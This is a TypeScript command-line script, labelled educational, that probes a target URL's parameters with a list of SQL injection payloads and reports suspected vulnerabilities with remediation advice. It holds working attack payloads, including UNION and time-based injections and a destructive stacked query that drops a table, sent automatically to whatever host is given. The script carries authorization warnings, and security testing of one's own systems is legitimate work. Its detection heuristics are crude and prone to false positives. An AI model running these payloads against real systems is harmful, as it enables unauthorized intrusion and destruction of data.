#!/usr/bin/env bun
/**
 * SQL Injection Tester - Educational tool to test for SQL injection vulnerabilities
 * Usage: bun run sql-injection-tester.ts <url>
 * ⚠️  WARNING: Only use on authorized targets for educational purposes!
 */

interface TestPayload {
  name: string;
  payload: string;
  description: string;
  severity: 'high' | 'medium' | 'low';
}

interface TestResult {
  url: string;
  parameter: string;
  payload: string;
  vulnerable: boolean;
  evidence: string;
  severity: string;
}

// 常见的SQL注入测试载荷
const SQL_PAYLOADS: TestPayload[] = [
  {
    name: 'Basic SQL Injection',
    payload: "' OR '1'='1",
    description: '经典SQL注入，测试基本注入漏洞',
    severity: 'high'
  },
  {
    name: 'Comment Based Injection',
    payload: "' OR 1=1--",
    description: '基于注释的SQL注入',
    severity: 'high'
  },
  {
    name: 'Union Based Injection',
    payload: "' UNION SELECT NULL,NULL,NULL--",
    description: 'Union查询注入，尝试提取数据',
    severity: 'high'
  },
  {
    name: 'Time Based Injection',
    payload: "'; WAITFOR DELAY '00:00:05'--",
    description: '基于时间延迟的盲注',
    severity: 'medium'
  },
  {
    name: 'Error Based Injection',
    payload: "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
    description: '基于错误信息的注入',
    severity: 'medium'
  },
  {
    name: 'Boolean Based Injection',
    payload: "' AND 1=1--",
    description: '布尔盲注，测试逻辑漏洞',
    severity: 'low'
  },
  {
    name: 'Stacked Queries',
    payload: "'; DROP TABLE test--",
    description: '堆叠查询注入（极其危险）',
    severity: 'high'
  },
  {
    name: 'MySQL Specific',
    payload: "' OR 1=1#",
    description: 'MySQL特定的注释注入',
    severity: 'medium'
  }
];

// 常见的SQL错误特征
const SQL_ERROR_PATTERNS = [
  /SQL syntax.*MySQL/i,
  /Warning.*mysql_/i,
  /PostgreSQL.*ERROR/i,
  /Warning.*pg_/i,
  /ORA-\d{5}/i,
  /Microsoft SQL Server/i,
  /SQLite3::SQLException/i,
  /SQLite error/i,
  /Unclosed quotation mark/i,
  /quoted string not properly terminated/i
];

/**
 * 分析响应是否包含SQL错误
 */
function analyzeForSQLErrors(response: string): boolean {
  return SQL_ERROR_PATTERNS.some(pattern => pattern.test(response));
}

/**
 * 测试单个URL参数
 */
async function testParameter(
  baseUrl: string,
  parameter: string,
  payload: TestPayload
): Promise<TestResult | null> {
  try {
    // 构造测试URL
    const testUrl = new URL(baseUrl);
    testUrl.searchParams.set(parameter, payload.payload);

    const startTime = Date.now();
    const response = await fetch(testUrl.toString(), {
      method: 'GET',
      headers: {
        'User-Agent': 'SQL-Injection-Tester/1.0'
      }
    });
    const responseTime = Date.now() - startTime;

    const responseText = await response.text();

    // 检查SQL错误
    const hasSQLError = analyzeForSQLErrors(responseText);

    // 检查时间延迟（针对时间盲注）
    const hasTimeDelay = responseTime > 4500; // 大于4.5秒视为可疑

    // 检查响应状态变化
    const statusChanged = response.status !== 200;

    let vulnerable = false;
    let evidence = '';

    if (hasSQLError) {
      vulnerable = true;
      evidence = 'SQL错误信息泄露';
    } else if (hasTimeDelay && payload.name.includes('Time')) {
      vulnerable = true;
      evidence = `响应时间异常 (${responseTime}ms)`;
    } else if (statusChanged && payload.name.includes('Boolean')) {
      vulnerable = true;
      evidence = `响应状态变化 (${response.status})`;
    } else if (responseText.length > 0 && responseText.includes(payload.payload)) {
      vulnerable = true;
      evidence = '载荷被反射到响应中';
    }

    if (vulnerable) {
      return {
        url: testUrl.toString(),
        parameter,
        payload: payload.payload,
        vulnerable: true,
        evidence,
        severity: payload.severity
      };
    }

    return null;

  } catch (error) {
    return null;
  }
}

/**
 * 从URL中提取参数
 */
function extractParameters(url: string): string[] {
  try {
    const urlObj = new URL(url);
    return Array.from(urlObj.searchParams.keys());
  } catch {
    return [];
  }
}

/**
 * 获取常见的测试参数
 */
function getCommonParameters(): string[] {
  return [
    'id', 'user', 'username', 'name', 'search', 'query', 'q',
    'page', 'category', 'product', 'item', 'article', 'post',
    'email', 'password', 'login', 'auth', 'token', 'key',
    'file', 'document', 'download', 'view', 'show', 'display'
  ];
}

/**
 * 显示测试结果
 */
function displayResults(results: TestResult[], targetUrl: string): void {
  console.log('\n═════════════════════════════════════════════════════');
  console.log('🔐 SQL Injection Test Results');
  console.log('═════════════════════════════════════════════════════\n');

  if (results.length === 0) {
    console.log('✅ No SQL injection vulnerabilities detected!');
    console.log('\n📊 Test Summary:');
    console.log('───────────────────────────────────────────────────');
    console.log('• All tested parameters appear to be secure');
    console.log('• No SQL error messages detected');
    console.log('• No suspicious response delays observed');
    return;
  }

  console.log(`⚠️  Found ${results.length} potential vulnerabilities!\n`);

  // 按严重程度分组
  const high = results.filter(r => r.severity === 'high');
  const medium = results.filter(r => r.severity === 'medium');
  const low = results.filter(r => r.severity === 'low');

  const displayResults = (results: TestResult[], emoji: string, label: string) => {
    if (results.length === 0) return;

    console.log(`${emoji} ${label}:`);
    console.log('───────────────────────────────────────────────────');

    results.forEach(result => {
      console.log(`\n🔸 Parameter: ${result.parameter}`);
      console.log(`   URL: ${result.url.substring(0, 60)}...`);
      console.log(`   Payload: ${result.payload.substring(0, 40)}...`);
      console.log(`   Evidence: ${result.evidence}`);
      console.log(`   Severity: ${result.severity.toUpperCase()}`);
    });
    console.log();
  };

  displayResults(high, '🔴', 'HIGH SEVERITY');
  displayResults(medium, '🟡', 'MEDIUM SEVERITY');
  displayResults(low, '🟠', 'LOW SEVERITY');

  console.log('═════════════════════════════════════════════════════');

  // 安全建议
  console.log('\n💡 SECURITY RECOMMENDATIONS:');
  console.log('───────────────────────────────────────────────────');
  console.log('1. Use parameterized queries (prepared statements)');
  console.log('2. Implement input validation and sanitization');
  console.log('3. Use ORM frameworks that handle SQL escaping');
  console.log('4. Apply least privilege database access');
  console.log('5. Implement Web Application Firewall (WAF)');
  console.log('6. Regular security testing and code reviews');
  console.log('7. Keep database software updated');
}

/**
 * 主函数
 */
async function main() {
  const args = process.argv.slice(2);

  if (args.length === 0) {
    console.log(`
🔐 SQL Injection Tester - Educational Security Tool

⚠️  WARNING: This tool is for EDUCATIONAL PURPOSES ONLY!
    Only use on systems you own or have explicit permission to test.

Usage:
  bun run sql-injection-tester.ts <url> [parameters...]

Examples:
  bun run sql-injection-tester.ts "https://example.com/page?id=1"
  bun run sql-injection-tester.ts "https://example.com/search?q=test" id query
  bun run sql-injection-tester.ts "https://example.com/api/users?id=1"

This tool tests for:
  • SQL injection vulnerabilities
  • SQL error message disclosure
  • Time-based blind injection
  • Boolean-based injection
  • Various injection techniques

⚠️  Unauthorized testing is illegal!
    `);
    process.exit(1);
  }

  const targetUrl = args[0];

  console.log('🔐 SQL Injection Tester');
  console.log('═════════════════════════════════════════════════════');
  console.log('\n⚠️  EDUCATIONAL USE ONLY!');
  console.log('Only test systems you own or have permission to test.\n');

  try {
    // 获取要测试的参数
    let parameters = extractParameters(targetUrl);

    if (parameters.length === 0) {
      console.log('📝 No parameters found in URL, using common test parameters...');
      parameters = getCommonParameters().slice(0, 5);
    }

    // 如果命令行指定了参数，使用指定的
    if (args.length > 1) {
      parameters = args.slice(1);
    }

    console.log(`🎯 Target: ${targetUrl}`);
    console.log(`📋 Testing ${parameters.length} parameters`);
    console.log(`🔬 Testing ${SQL_PAYLOADS.length} injection techniques\n`);

    const results: TestResult[] = [];
    let testCount = 0;
    const totalTests = parameters.length * SQL_PAYLOADS.length;

    // 测试每个参数
    for (const param of parameters) {
      console.log(`🔍 Testing parameter: ${param}`);

      for (const payload of SQL_PAYLOADS) {
        testCount++;
        process.stdout.write(`\r   Progress: ${testCount}/${totalTests}`);

        const result = await testParameter(targetUrl, param, payload);
        if (result) {
          results.push(result);
          console.log(`\n   ⚠️  Potential vulnerability found!`);
        }
      }

      console.log(); // 换行
    }

    console.log('\n✅ Testing completed!\n');
    displayResults(results, targetUrl);

  } catch (error) {
    console.error(`\n❌ Error: ${error instanceof Error ? error.message : 'Unknown error'}`);
    process.exit(1);
  }
}

// 运行主函数
main().catch(console.error);
